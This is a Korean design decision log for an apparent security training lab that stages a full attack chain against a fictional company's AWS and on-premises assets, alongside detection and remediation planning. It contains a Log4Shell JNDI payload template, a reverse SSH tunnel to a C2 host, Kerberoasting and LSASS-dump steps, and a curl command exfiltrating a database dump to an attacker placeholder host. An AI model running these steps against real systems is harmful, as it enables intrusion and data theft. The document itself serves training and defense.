# 설계 결정 대장 (Decision Log)

> **목적:** 중요한 설계 결정의 **이유**(D-xx), 아직 정하지 않은 것(O-xx), 원본 참조 문서의 개정 목록을 기록한다. **값 자체는 각 소유 문서에 있다**(`project-plan.md` §7). 값이 바뀌면 소유 문서를 고치고, 이유를 남길 만한 결정일 때만 여기에 D 항목을 추가한다.
> **근거 열의 "계획서 v2.0"**은 2026-12-04 합의한 계획서 원문(커밋 `d4d1f55`)을 뜻한다. D-01~D-25는 그 원문과 `reference/` 참조 문서 사이의 불일치를 판정한 기록이다. 판정 당시 원칙: 원문에 명시된 값을 따르고, 원문에 없는 값은 실제 구축 기록(DB 명세서, 온프레미스 구축 계획 등)을 우선하며, 그래도 정해지지 않으면 `[미정]`으로 남겨 담당자를 지정한다.

## 1. 확정 결정 (D-xx)

D-01~D-25를 판정한 과정이다.

```mermaid
flowchart LR
  REF["reference/ 참조 문서<br/>클라우드 V1.2 · DB 명세서<br/>AD 기록 · 기업 프로파일"] --> CMP{"계획서 v2.0과 비교"}
  PLAN["계획서 v2.0 원문"] --> CMP
  CMP -->|"원문에 명시"| D1["원문 값 채택"]
  CMP -->|"원문에 없음"| D2["실제 구축 기록 우선"]
  CMP -->|"근거 없음"| O["O-xx 미정<br/>담당 지정"]
  D1 --> DX["D-xx 기록"]
  D2 --> DX
  DX --> SSOT["00-ssot 소유 문서 반영"]
  SSOT --> PART["01~06 파트 문서"]
  DX --> REV["§3 참조 문서 개정 목록"]
```

| ID | 항목 | 확정값 | 버린 값 (출처) | 근거 |
| --- | --- | --- | --- | --- |
| D-01 | 대외 도메인 | `skylogis.co` / 모기업 `skygroup.co` (`finance@skygroup.co`) | `skylogis.com`, `skygroup.com` (기업 프로파일, 구 공격 시나리오) | 계획서 v2.0 2장 |
| D-02 | AWS↔온프레미스 VPN | WireGuard `UDP 51820` (차단 시 `443`), 게이트웨이 EC2 ↔ `SKY-FW01` | Tailscale (기업 프로파일) | 계획서 v2.0 3장, 클라우드 세부계획서 V1.2 §1.2 |
| D-03 | 2단계 피싱 기법 | 취약 WinRAR 6.22 **CVE-2023-38831** 압축파일, 발신 사칭 `lee.jh@skylogis.co`, 첨부 `2025년 12월 결산 제출 패키지.zip` | Office 매크로 `.xlsm`, `finance@skygroup.com` 직접 사칭 (구 공격 시나리오, 프로파일) | 계획서 v2.0 2·5장 |
| D-04 | 피싱 표적 부서 | **경영지원팀** 업무 PC `SKY-PC01` | 물류운영팀 PC (온프레미스 구축 계획, 프로파일) | 계획서 v2.0 2·4장 |
| D-05 | Kerberoasting 대상 | 퇴사자 SPN 계정 `kim.jh2`(= `EMP-011`) + 백업 서비스 계정 `svc_backup`(Domain Admins) | `svc_wms` 단독 크랙 (프로파일, 온프레미스 구축 계획) | 계획서 v2.0 5장. `svc_wms`는 **강한 암호의 정상 SPN 계정**으로만 유지(크랙 실패 대조군, 4769 기준선) |
| D-06 | 웹 앱 DB 계정 | `webapp_user` — `shipment_recipients` **접근 불가** | `sky_portal_app` + `skylogis_db.*` 전체 SELECT (웹서버 설계서 V1.2 §4.4) | 계획서 v2.0 2·4장, DB 명세서 §2-1 |
| D-07 | DB 스키마 | DB 명세서 기준 8테이블 36,773행 (`shipments`, `shipment_recipients`, `shipment_events`, `partners`, `partner_contacts`, `logistics_centers`, `portal_downloads`, `employees`) | 웹서버 설계서 V1.2의 3테이블 스키마, API 설계 초안의 `customers`·`delivery_orders` | 실제 입력 완료된 시드. 계획서 v2.0의 `shipment_recipients`·`employees`와 일치 |
| D-08 | 운송장 번호 형식 | `SL-YYYYMM-NNNNNN` (예: `SL-202612-000003`), 입력 검증 정규식 `^SL-[0-9]{6}-[0-9]{6}$` | `SKY202612030001`·`^SKY[0-9]{12}$` (웹서버 설계서), `SK-2026-0001` (온프레미스 구축 계획) | DB 시드 실데이터 |
| D-09 | 워터링홀 교체 파일 | `/var/www/skylogis/downloads/skylogis_waybill_form.zip` (URL `/downloads/skylogis_waybill_form.zip`) | `SkyLogis_Waybill_Template_2026.xlsx` (웹서버 설계서 §3.4·§4.2) | 사용자 확정(2026-12-05). DB `portal_downloads` 시드와 일치 |
| D-10 | 온프레미스 호스트명 | `SKY-FW01`(pfSense+Suricata), `SKY-SIEM01`(Wazuh), `SKY-AI01`(AI 서버), `SKY-PC01`, `SKY-DC01`, `SKY-DB01`, `SKY-API01` | `sky-pfsense`, `sky-wazuh` (SSOT 초안), `SKY-VPN01`(별도 VPN 라우터 — WireGuard가 pfSense에 통합되어 폐기) | 사용자 확정(2026-12-05). 프로파일 명명 규칙(온프레미스 대문자 `SKY-`) |
| D-11 | AD 계정명 | `sAMAccountName` = 사번 `EMP-###`, `mail` = `<이메일>@skylogis.co`, `employeeID` = 사번. 서비스 계정은 `svc_*` | 계획서 v2.0의 `lee.jh`·`kim.jh2`를 계정명으로 쓰는 해석 | 사용자 확정(2026-12-05). 계획서 v2.0의 `kim.jh2`·`lee.jh`는 **메일 주소 로컬파트**로 해석 |
| D-12 | 직원 명부·부서 | DB 명세서 20명 (물류운영 6 / 고객지원 3 / IT운영 3 / 경영지원 5 / 정보보안 3) | AD 구성 기록의 8·5·4·3명(경영지원팀 없음, 구 명부 `최락영` 등) | 계획서 v2.0이 경영지원팀을 요구. AD는 `employees.csv`(DB 명세서)로 재적용 |
| D-13 | 업무 PC 주소 | `SKY-PC01` = `10.20.20.10` | `10.20.20.100` (방화벽 설정 메모) | 계획서 v2.0 구성도 |
| D-14 | AI 서버 | `SKY-AI01` `10.20.40.20`, 노트북 C, Ubuntu Server 24.04, **로컬 LLM(Ollama 등)** | 외부 LLM API | 계획서 v2.0 구성도 + 사용자 확정(2026-12-05). 관제망 폐쇄 유지 |
| D-15 | 관제망 호스트 유선 주소 | 노트북 A `10.20.40.201`, B `10.20.40.202`, C `10.20.40.203` (게이트웨이 비움) | B `10.20.40.20`·A `10.20.40.2` (온프레미스 구축 계획) | `.20`은 D-14의 AI 서버와 충돌. 공유기 연결 가이드라인 값 채택, C는 연번 부여 |
| D-16 | 관제망 L2 장비 | 인터넷 업링크 없는 L2 스위치. **WAN 포트를 비운 공유기의 LAN 포트**를 스위치로 써도 동일 | — | 계획서 v2.0 4장, 공유기 연결 가이드라인 |
| D-17 | pfSense 인터페이스 이름 | `WAN`(VMware NAT) / `WORK`(10.20.20.1) / `DC`(서버망 10.20.30.1) / `SIEM`(관제망 10.20.40.1) / `OPT_WG`(`tun_wg0`, 10.99.0.2) | `SERVER`·`OPT` (온프레미스 구축 계획) | 실제 pfSense 설정 이름(2026-12-04 방화벽 메모). 문서에서는 `DC(서버망)`으로 병기 |
| D-18 | 시간 기준 | 전 자산 **UTC**. AWS는 Time Sync `169.254.169.123`, 온프레미스는 `SKY-FW01` NTP(`10.20.x.1`) 단일 기준원 | 로컬 KST 혼용 (DB 시드 주석의 KST) | 클라우드 세부계획서 §5. 시드 데이터의 업무 시각 값은 합성값이므로 그대로 둔다 |
| D-19 | 웹 EC2 관리 접속 | **SSM Session Manager 전용** (SSH 22 차단, `.pem` 미사용) | SSH(Gateway 경유) + `.pem` (SSOT 초안 계정 대장) | 클라우드 세부계획서 §1.1 |
| D-20 | 실습 비밀번호 기록 | `accounts-registry.md`에 **직접 기록** (Private 레포). 실제 AWS 키·팀원 개인 공인 IP·개인 이메일·개인 GitHub 계정은 계속 금지 | `credentials.local.md` 분리안 | 사용자 확정(2026-12-05) |
| D-21 | 웹 EC2 `auditd` 범위 | 웹 서비스 계정(`skylogis` uid 1500)·Nginx(`www-data` uid 33)의 `execve`/`execveat` 전체 + **`auid>=1000` 사용자 실행 전체 추가** | uid 1500/33만 (웹서버 설계서 §5.1) | 계획서 v2.0 "auditd 전체 execve" 충족. `wazuh-syscheckd` 제외 규칙은 유지 |
| D-22 | Suricata 관측 인터페이스 | `WORK`, `DC(서버망)` 내부 인터페이스. `tun_wg0`에는 붙이지 않음 | — | 클라우드 세부계획서 §3.3. 복호화 후 서버망에서 `10.30.20.10` 원 IP 관측 |
| D-23 | 웹 EC2 → SKY-API01 | `OPT_WG`에서 `10.30.20.10 → 10.20.30.30:5000/TCP` 허용 (고객 조회 API) | 미기재 (계획서 v2.0 네트워크 흐름) | 고객조회 API 명세. 계획서 v2.0 4장 '추가 자산' |
| D-24 | Wazuh 버전 | Manager `4.14.11`, 에이전트는 `<= 4.14.11` 고정(`apt-mark hold`) | — | 클라우드 세부계획서 §3.4 |
| D-25 | `webapp_user` 접속 출발지 | 기준선 `'webapp_user'@'%'` (의도된 느슨함) → 5단계 `@'10.30.20.10'`으로 축소 | `@10.30.20.10` 처음부터 고정 | DB 명세서 기준선 유지, 재발방지 항목으로 이관 |
| D-26 | 문서 체계 | `project-plan.md`는 목적·원칙·범위·절차만 담는 **살아 있는 개요**. 각 값은 소유 문서 한 곳에만 정의(`project-plan.md` §7). 계획서 v2.0 원문은 커밋 `d4d1f55`와 `reference/` 원본으로만 보존. 파일명에 버전을 붙이지 않음(`architecture.png` 포함) | 계획서 원문 사본을 수정 금지 정본으로 두고 docs와 이중 유지 | 사용자 확정(2026-12-05). 계획 변경 시 한 곳만 고치기 위함 |
| D-27 | 안전 원칙 S-06 문구 | 공개 레드팀 도구는 랩 자산 대상으로만 허용, 야생 샘플·실제 암호화 랜섬웨어·자가 전파 코드 금지, 자체 페이로드는 무해한 동작만 | "실제 악성코드 금지, 에뮬레이션·모사 파일만" (모호해 Mimikatz 등 계획된 도구와 충돌) | 사용자 확정(2026-12-05) |
| D-28 | AI 작업 규칙 체계 | `AGENTS.md`를 작업 규칙 정본으로 두고 `CLAUDE.md`는 `@AGENTS.md` import만. AI는 `skylogis-docs/`에서 실행, 커밋은 자유·push는 사람 요청 시에만. 링크 검사 `tools/check-links.mjs` 추가 | 규칙을 README와 AGENTS에 나눠 기술, AI 커밋 권한 미정 | 사용자 확정(2026-12-05). 하위 에이전트 검토 2회 반영 |
| D-29 | 지원 AI 도구 | Claude Code·Gemini CLI·Codex가 같은 `AGENTS.md`를 읽게 함: Codex는 직접, Claude Code는 `CLAUDE.md`(`@AGENTS.md`), Gemini CLI는 `GEMINI.md`(`@./AGENTS.md`). Gemini는 `.gemini/settings.json`의 `context.fileName` 대신 import 방식 채택. `AGENTS.md`는 30KB 이하 유지 | Gemini `context.fileName` 설정 방식, 도구별 규칙 파일 따로 작성 | 사용자 요청(2026-12-05). 근거: Gemini CLI 문서(신뢰하지 않는 폴더에서는 프로젝트 `.gemini/settings.json`을 읽지 않음, `@` import 지원), Codex 문서(Git 루트→실행 위치로 `AGENTS.md` 탐색, 기본 32KiB 제한) |
| D-30 | 팀 역할 체계 | 기능 단위 역할 코드 12개(R-PM·DOC·AWS·NET·WIN·DB·SIEM·AI·ATK·DFIR·REM·ISMS) + R-ALL, 파트마다 정·부 담당, WBS 작업과 문서 머리말 양쪽에 배정. 사람 이름은 `wbs-schedule.md` §1에만 쓴다 | 역할 코드 4개(R-CLD·ONP·SOC·ATK), README R&R 표 | 사용자 확정(2026-12-05). 코드 목록은 사용자 승인 11개에 산출물 5~7·컴플라이언스 정 담당을 담기 위해 R-ISMS를 추가 |
| D-31 | AI 노드 설계 | `SKY-AI01` = 노트북 C(ASUS TUF A14 `FA401UU-RG032`)에 Ubuntu 24.04 직접 설치(VM 아님), USB 유선랜 `10.20.40.20`. 입력은 Wazuh `alerts.json` 단일(SSH/SCP 22, 인덱서 9200 미사용), S3 증거 로그는 AI 입력 제외. Ollama 모델 `skylogis-qwen3:8b`·`skylogis-exaone:7.8b`·`skylogis-fsec:8b`(Foundation-Sec 1.1), `num_gpu 99`. D-15의 노트북 C 호스트 주소 `10.20.40.203`은 폐기 | 인덱서 `ai_reader` 9200 조회, 노트북 C VM + 호스트 `.203`, 모델 미정(O-09) | 원본 05 세부계획서 V1.2·06 가이드·07 실측 기록(사용자 제공 2026-12-05) |
| D-32 | 1단계 JNDI 콜백 수신 경로 (C2 EC2) | 전용 C2 EC2(`skylogis-c2-ec2`, `t3.micro`, Ubuntu 24.04, 8 GB) `skylogis-pub-2a` 서브넷, EIP 할당. Kali → C2 EC2 SSH 리버스 터널(`ssh -R 1389:localhost:1389 -R 8888:localhost:8888 -R 4444:localhost:4444 ubuntu@<C2_EIP>`), 웹 EC2 → C2 EC2는 VPC 로컬 경로(`10.30.0.0/16 → local`). SG `skylogis-c2-sg`: 인바운드 SSH 22 ← Kali IP `/32`, 1389·8888·4444 ← `skylogis-web-sg`. `sshd_config`에 `GatewayPorts yes`. IAM 역할 없음. JNDI 페이로드 `${jndi:ldap://<C2_PRIVATE_IP>:1389/...}`. 실습 종료 후 즉시 terminate | 교육장 공유기 포트포워딩(NAT 뒤 Kali 직접 수신 불가), 핫스팟 공인 IP(불안정), GW EC2 경유(VPN 전용 역할 훼손), Kali를 WireGuard 피어로 추가(관제망·공격망 경계 훼손) | 사용자 확정(2026-12-05). APT 공격자가 자체 C2 인프라를 운영하는 현실적 시나리오에 가장 부합 |
| D-33 | 피싱 수신 직원 | `EMP-014` 강현우(`kang.hw@skylogis.co`, 경영지원팀 `GG_Finance`). `SKY-PC01` 일상 로그온 사용자. 결산 실무 담당으로 피싱 프리텍스트("결산 누락분 긴급 요청")에 자연스러운 수신자 | 경영지원팀 `EMP-013`~`EMP-017` 나머지 4명 | 사용자 확정(2026-12-05). 결산 실무 담당 직원이 가장 자연스러운 표적 |
| D-34 | Defender 상태 (`SKY-PC01`·`SKY-DC01`) | GPO로 **실시간 보호 끔**(`DisableRealtimeMonitoring = 1`). "보안 솔루션 미도입 중소기업" 설정 미흡 재현. 5단계 재발방지에서 실시간 보호 복원 + 정책 감사 항목으로 전환 | 실습 폴더 예외(예외 경로 사전 지정 필요, 예상 못한 차단 위험), Defender 유지(Mimikatz·SharpHound 등 3단계 도구 차단으로 킬체인 단절) | 사용자 확정(2026-12-05). 탐지 주체는 Wazuh+Suricata이며 Defender가 아님. 엔드포인트 보안 미도입이 진단 항목(ISMS-P 2.10.9) |
| D-35 | LSASS 덤프용 로컬 관리자 확보 경로 | `GG_ITOps` AD 그룹을 `SKY-PC01` 로컬 Administrators에 GPO 제한 그룹(`Restricted Groups`)으로 추가. 3단계에서 Kerberoasting으로 크랙한 `EMP-011`(퇴사자, `GG_ITOps` 소속)의 자격증명으로 `runas` → 로컬 관리자 권한 획득 → Mimikatz LSASS 덤프. 5단계 재발방지: LAPS 도입 + GPO 제한 그룹 정리 + 퇴사자 계정 회수 | ② 수신 직원(`EMP-014`)에게 로컬 관리자 직접 부여(크랙 결과 불필요, 킬체인 단절), ③ IT 관리자 도메인 세션 잔존(Token Impersonation, 별도 도구·복잡도 증가) | 사용자 확정(2026-12-05). Kerberoasting → 크랙 → 로컬관리자 → LSASS 연쇄가 가장 자연스럽고, 퇴사자 계정 미회수의 위험을 직접 증명(ISMS-P 2.2.5·2.5.1) |
| D-36 | 피싱 메일 전달 경로 | 1단계에서 장악한 웹 EC2(`skylogis` 셸, `10.30.20.10`)에서 `swaks`로 hMailServer(`SKY-DC01`, `10.20.30.10:25`)에 직접 발송. `OPT_WG` 방화벽 규칙 G3-1(`H_WEB → H_DC : 25/TCP` Pass) 추가 — 포털 알림 메일 업무로 정당화되는 "설정 미흡" 기준선. hMailServer IP 허용 범위에 `10.30.20.10` 추가. 5단계 재발방지: `OPT_WG` 25 규칙 삭제 + hMailServer SMTP 인증 필수화 | ② `SKY-FW01` WAN 25 포트포워딩(계획서 v2.0 "WAN 노출 금지" 위반), ③ 업무망 내부 발송 모사(외부 공격자 경로 재현 불가, 단계 간 연결 소멸) | 사용자 확정(2026-12-05). 1단계(웹 셸)→2단계(피싱)의 단계 간 의존이 킬체인 핵심 연결고리. 공격자가 정상 인프라를 악용하는 현실적 시나리오 |
| D-37 | 코드 레포 운영 방식 | 통합 코드 레포 `skylogis-project/`는 마지막에 하나로 합친다. 그 전까지 파트별 개인 레포로 운영하되, 레포 안의 경로를 처음부터 통합 레포의 최종 경로로 둔다. 클라우드 파트: `infra/cloud/terraform/`·`infra/cloud/bootstrap/`(레포 `skylogis-cloud`), `infra/cloud/portal/`(레포 `skylogis-web`). `.gitignore`·`.gitattributes`는 레포 루트가 아니라 파트 폴더 안에 둔다(병합 시 충돌 방지). `.github/workflows/`만 GitHub 규칙상 루트 | 레포 `skylogis-infra`(`terraform/`·`bootstrap/`)·`skylogis-portal`(루트에 바로 소스) | 사용자 확정(2026-12-05) |
| D-38 | 모기업 제출 결산 파일 위치 | `\\SKY-DC01\Finance` SMB 공유 폴더. NTFS: `GG_Finance` 읽기·쓰기, `Domain Admins` 모든 권한. 더미 파일 `모기업_결산_202612.xlsx`. 4단계 A4-05에서 DA로 SMB 접근 → 오염본 교체. Wazuh FIM(syscheck) 실시간 감시 대상. 5단계 `.SKYLOCK` 대상에도 포함. 제출 모사: 랩 내부 메일 또는 폴더 이동(실제 외부 발송 금지) | ② `SKY-PC01` 로컬(stage5 랜섬웨어 대상과 역할 중복, 중요 제출 파일을 PC에만 두는 것은 비현실적), ③ 메일 첨부 발송 모사(구현 과도, 외부 발송 불가) | 사용자 확정(2026-12-05). 중소기업이 DC 공유 폴더로 부서 문서를 관리하는 현실적 패턴. DC 접근 로그(5140·4663) + FIM 변경 탐지로 룰 ON 검증 가능 |
| D-39 | 5단계 DB 덤프 경로 | DC `svc_backup` 예약작업(`SkyLogis_DB_Backup`)에 MySQL 백업 계정(`backup_admin`) 평문 credential 보관. DA 권한으로 `schtasks /query /tn "SkyLogis_DB_Backup" /xml` → 평문 발견 → `SKY-DB01:3306` 직접 접속 → `SELECT * FROM shipment_recipients` 덤프. `backup_admin`은 `skylogis_db` 전체 `ALL PRIVILEGES`(과도 권한). `ufw`에 `10.20.30.10 → 3306` 허용(백업 업무 정당화). 5단계 재발방지: 평문 제거(자격 증명 관리자), `backup_admin` 최소 권한, 3306 출발지 한정 | ② `SKY-API01` `api.env`의 `customer_api` 탈취(1단계 `application.properties`와 패턴 중복), ③ `SKY-DB01` OS 직접 접근(경로 단순, 증거·교훈 적음) | 사용자 확정(2026-12-05). 예약작업 평문 credential은 실무에서 흔한 취약점이며 ISMS-P 2.5.4(접근권한 관리)·2.9.1(접근통제) 갭을 명확히 시연 |
| D-40 | 5단계 유출 채널 | `SKY-DC01`에서 `curl`로 Kali 수신 서버(`python3 -m http.server` 또는 `nc -l`)에 HTTPS/HTTP 전송. 덤프 ZIP을 `curl -X POST -F "file=@dump.zip" http://<Kali_IP>:<PORT>/upload`로 전송. `SKY-FW01` 기본 정책이 서버망→WAN 아웃바운드를 허용하는 "설정 미흡" 기준선(5단계 재발방지에서 차단). Suricata `ET POLICY` 대용량 외부 전송 탐지, filterlog 세션 기록 | ② DNS 터널링(구현 복잡도 높고 추가 도구 필요, 교육 초점 분산), ③ `nc` 평문(현실성 낮음) | 사용자 확정(2026-12-05). HTTP 기반 유출은 실무에서 가장 흔한 패턴이며 Suricata 룰로 대용량 외부 전송 탐지를 자연스럽게 시연 |
| D-41 | AI 파트 코드 레포 | 개인 레포 `skylogis-ai`, 코드 경로 `ai/` (D-37 방식) | 레포 없이 장비에서만 작업 | 사용자 확정(2026-12-07) |
| D-42 | 클라우드 운영 방식 | 12/07 apply 이후 12/28 해체까지 웹·GW·ALB **상시 가동**. 중지·destroy 없이 변경은 CI `apply`로만 반영(웹·GW는 `ignore_changes = [ami, user_data]`라 교체 없음, GW는 WG 키 변경 시에만 교체). Route 53 호스팅 존은 bootstrap 소유로 상시 유지. C2 EC2는 D-43 | 실습 외 시간 EC2 Stop(야간·주말 중지 4주 약 `$48.5`), 매일 전체 destroy(12/04 — 재생성 때 호스팅 존 NS 변경·포털 재배포·WG/Wazuh 재설정 필요), ALB만 끄는 토글(평일 9~21시 약 `$19`) | 사용자 확정(2026-12-07). 21일 상시 가동 약 `$42~49`로 크레딧 `$150` 안에서 충분하고, 재기동·재설정 부담과 증거 연속성 단절을 없앰 |
| D-43 | C2 EC2 운영 방식 | `skylogis-c2-ec2`도 12/28 해체까지 **상시 가동**(`TFVARS` `enable_c2 = true`). 공격이 없을 때는 Kali SSH 리버스 터널만 끊는다(1389·8888·4444는 터널이 붙어 있을 때만 응답). 노출: SSH 22는 Kali `/32`만·키 인증만, 콜백 포트는 `skylogis-web-sg`에서만, IAM 역할 없음. 해체 때 `enable_c2 = false`로 일괄 삭제. D-32의 경로·SG 설계는 그대로 | D-32의 공격일에만 `enable_c2 = true`, 실습 종료 후 즉시 terminate(공격일마다 `TFVARS` 통째 갱신·새 EIP를 Kali에 재설정) | 사용자 확정(2026-12-07). 21일 추가 비용 약 `$9`로 작고, 공격 준비 절차와 C2 IP 변경을 없앰 |
| D-44 | AI 수집 전용 계정 | `SKY-SIEM01`에 전용 읽기 계정 `alertfetch` 신설: `wazuh` 그룹만, sudo 없음, SSH 키 인증 전용(비밀번호 로그인 비활성). `SKY-AI01`에서 `scp alertfetch@10.20.40.10:/var/ossec/logs/alerts/alerts.json`로 수집. 기존 `skysiem` 겸용을 중단하여 최소권한 원칙 준수 | ② `skysiem` 유지 + SSH 키 전환(sudo 과잉 권한 잔존), ③ 현 상태 유지(sudo+비밀번호 인증 위험 수용) | 사용자 확정(2026-12-07). 보안 교육 프로젝트에서 최소권한 원칙 시연, 작업량 소규모(계정 1개 + SSH 키 배포) |
| D-45 | 5단계 `X-Api-Version` 허용값 | 헤더 **없음 또는 `v1`만** 허용, 그 밖의 값은 로깅 전에 `400`(`invalid_api_version`). 대소문자 구분 | 미기재(`secure-coding-and-hardening.md` §1 "허용값 목록") | 사용자 확정(2026-12-07). 포털 API 버전이 하나뿐이고 정상 이용자는 헤더를 보내지 않음 → 정상 조회 영향 없음 |
| D-46 | `SKY-AI01` 개발·시연 네트워크 운영 방식 | 구축·개발 중 USB 유선랜(`10.20.40.20/24`, 게이트웨이·DNS 없음, `never-default`) + Wi-Fi 동시 연결 허용(`net.ipv4.ip_forward=0`, 공유·브리지 금지 — S-05 준수). 전환 스크립트 대신 UFW 기본 차단(`deny in/out`)을 상시 유지(유선: `10.20.40.10:22/443`, `10.20.40.1:123/udp`만 허용; 개발 중 Wi-Fi 송신·원격 SSH `22/tcp` 허용). 분석·시연 시 Wi-Fi OFF로 관제망 단독 격리(필요 시 `wlp3s0` 규칙 삭제 또는 `enable_soc_mode.sh` 병행) | 구축·개발 중 관제망 스위치와 Wi-Fi 동시 연결 금지, 매번 `enable_soc_mode.sh`↔`enable_online_mode.sh` 수동 전환 (`ai-anomaly-timeline-module.md` §11, `local-llm-setup-guide.md` STEP 6) | 사용자 확정(2026-12-07). 노트북 A·B 호스트와 동일한 유선 무-게이트웨이·무-포워딩 조건으로 S-05를 지키면서 개발 편의성을 확보하고, 상시 UFW + Wi-Fi 토글만으로 시연 시 격리 가능 |
| D-47 | 파트너 포털 로그인·담당 직원 조회 구조 | ① `partners.assigned_employee_no`(FK→`employees`, 물류운영팀 EMP-001~006 순환 배정) ② `partner_accounts`(`login_id` PK, `password_hash` bcrypt cost 12, `partner_id` FK, `failed_count`, `locked`, `last_login_at`) 신설 → **9테이블 36,774행**(D-07 8테이블에 추가). 데모 계정 `partner001` → `partner_id` 1(담당 EMP-001) ③ 포털은 뷰 `v_partner_manager`(물류운영팀만, DEFINER `root@localhost`)로만 담당자를 조회 ④ `webapp_user`의 `employees` 테이블 SELECT는 "뷰 전환 후 회수 누락" 권한으로 남겨 1단계 취약점으로 쓰고, 5단계에 회수 ⑤ `webapp_user`에 `partner_accounts` SELECT + `UPDATE (failed_count, locked, last_login_at)` 컬럼 단위만 부여 | 포털이 `employees`를 직접 JOIN(정상 조회가 Suricata `9000101`에 걸리고 5단계에 코드 수정 필요), `partners`에 로그인 컬럼 추가(거래처 원장·인증정보 혼재), 설정값 데모 인증 `partner01`(DB 비의존), 비밀번호 = `partner_code`(추측 가능 자격증명), `partner_accounts.contact_id`(담당 개념 혼동) | 사용자 확정(2026-12-07). 웹이 직원 명부에 닿는 업무 이유(거래처 담당자 표시)를 만들고, 필요 범위(물류운영팀 연락처)보다 넓은 권한이 남아 경영지원팀까지 노출되는 실무형 원인으로 정리. 구축된 DB에는 `infra/onprem/servers/sky-db01/migrate-partner-login.sql` 1회 실행 |
| D-48 | AI 파이프라인 모델 조합 및 결정론적 경계 | 2모델 역할 분리(안 B) 확정: AI-1·AI-3 주력 `skylogis-gemma4:e4b`(16K, `4,789 MiB`) → 배치 1회 스왑 → AI-2 한국어 보고서 `skylogis-exaone:7.8b`(8K, `5,129 MiB`, `settings.yaml` 1줄로 `skylogis-qwen3:8b`/단일 모델 무코드 전환). `--crosscheck` 시에만 배치 최말미 `skylogis-fsec:8b`(8K, 기본 OFF). 디코딩(`decode.py`)·타임테이블(Jinja2)·실선 브리지 4종·집계(`facts.json`)는 100% 결정론적 코드 전담. `bundle.chars_per_token = 2.2`(Q-07). 패키지 3(포렌식 CSV `dfir-*`)은 2.11에서 인터페이스만 예약 | 단일 모델 `qwen3.5:9b` 전 모듈 통합(안 A), 기존 `skylogis-qwen3:8b` 단독 주력(`04-ai` §7 초안), LLM 직접 Base64 디코딩 및 타임테이블 생성 | SKY-AI01 1·2차 GPU 실측 및 Phase 2 E2E 검증(`REPORT.md`, `REPORT_V2.md`, `v2_blind.md`, `run-20261207T074135Z.json`): ① 9/9 모델 Base64 디코딩 실패 → `decode.py` 분리 ② `qwen3.5:9b` 띄어쓰기 오류(`11.0→8.0→6.0건/회`)가 `weight_tokenizer_dominant`로 확정되어 AI-2 배제 ③ `gemma4:e4b`가 T1·T3 전 지표 1위 및 16K 여유 `1,352 MiB`, `exaone3.5:7.8b`가 AI-2 잔존율·띄어쓰기 `0.0`·VRAM 여유 우위 |
| D-49 | AI 보고서·검증·보안 세부 규칙 (U-03, U-06~U-09, 격리 가드) | ① 마스킹(U-03): 업무 이메일(`@skylogis.co`·`@skygroup.co`)·계정명·`EMP-xxx` 유지, 개인정보·비밀번호·해시·실공인IP만 마스킹 ② ATT&CK 허용목록(U-06): 킬체인 기법(33개) + 관측 `rule.mitre.id` ③ ISMS-P(U-07): `06-compliance` §3 17개 통제(2.2.5 포함) 단일 소스 + 통제별 관련 근거 사전 필터링(`cross_control_ref` 차단) ④ PDF(U-08): `weasyprint` 1클릭(미설치 시 HTML 폴백) ⑤ 72시간 신고 기한(U-09): 인지 시각(`awareness_utc`, 수동) + 72h ⑥ `mode=real`에서 온라인 네트워크 감지 시 실행 즉시 차단(`OnlineModeBlockedError`, exit 2) ⑦ `review.duckdb` 물리 분리 및 `confirmed` 3중 검증(`raw_viewed`+`reviewer`+`note`) | 전 계정 토큰화, MITRE 전체 오프라인 사본, `04-ai` §4 5개 도메인 수동 목록, `pandoc+LaTeX`, 최초 침투+72h 기준 | 사용자 확정(U-03, U-06~U-09, 2026-12-07) + 개인정보보호법 제34조 정합 + `04-ai` §9·§11 보안 원칙 코드 강제 |
| D-50 | AI 보고서 출력 형식·파일명 (D-49 ④ 대체) | 보고서는 **Markdown·HTML 2종만** 생성, 파일명 `skylogis-ai-report.md/.html` 고정(재생성 시 덮어씀, 생성 시각은 본문·`run-<UTC>.json`에 기록 — 산출물 명명 `skylogis-<내용>`·D-26 버전 없는 파일명과 정합). PDF는 HTML 브라우저 인쇄로 대체, DOCX(Pandoc)·WeasyPrint 제거. Streamlit Tab 3 다운로드도 같은 2종 | 4종(MD·HTML·PDF·DOCX) 동시 생성, 파일명 `report-<INC 번호>`(INC는 실행마다 재번호·보고서 1건에 다수 포함), `report-<run_id>`, `reports_<생성 UTC>` | 사용자 확정(2026-12-07): 실행마다 4개 파일 생성이 부담, DOCX 불필요 |
| D-51 | AI 실데이터 모드 네트워크 처리 (D-49 ⑥ 대체) | `mode=real`도 온라인 상태에서 **실행을 막지 않는다**. 실행 시 네트워크 상태(`network_mode`)를 `run-<UTC>.json`에 기록하고, 격리(`soc`)가 아니면 경고(`warnings`, 콘솔 `[WARN]`)만 남긴다. 실제 공격 로그 본 분석·시연 때만 Wi-Fi OFF(D-46) | D-49 ⑥ `OnlineModeBlockedError`(exit 2) 즉시 차단 | 사용자 확정(2026-12-07): 개발 중 샘플 데이터 수집·실행 때마다 Wi-Fi를 꺼야 해 불편. 격리 여부는 실행 기록으로 사후 확인 가능 |
| D-52 | `partner_accounts` 접근 격리 — API 서버 경유 (D-47 ⑤ 대체) | 파트너 로그인 자격증명(`partner_accounts`)을 고객 PII(`shipment_recipients`)/`customer_api` 격리(D-23)와 **동일 패턴으로 API 서버 뒤에 둔다.** `webapp_user`의 `partner_accounts` 직접 권한(SELECT·UPDATE)을 전부 회수하고, 신설 `partner_api`@`10.20.30.30`에 `SELECT` + `UPDATE(failed_count, locked, last_login_at)`만 부여. 포털 로그인은 웹이 DB를 직접 치지 않고 API 서버 인증 엔드포인트(`POST /api/partner/auth`)에 위임(웹은 username 로깅 → Log4Shell 주입 지점 유지). `webapp_user`는 담당자 표시용 `v_partner_manager` SELECT만 유지. 구축된 DB에는 `migrate-partner-api-segregation.sql` 1회 실행 | ② `webapp_user` 직접 SELECT 유지(의도된 과다권한) → 5단계 회수 — 폐기(고객 PII는 API 뒤인데 자격증명만 직접 노출하는 비일관 설계), ③ 같은 DB DEFINER 저장 프로시저로 단건 조회 — 폐기(`customer_api` 격리 패턴 미재사용) | 사용자 확정(2026-12-07). 고객 PII와 동일한 격리 수준을 파트너 자격증명에도 적용해 민감 데이터 접근 계층을 API 서버로 일관 통일. 신설 계정 `partner_api` 비밀번호는 `accounts-registry.md` §3 |
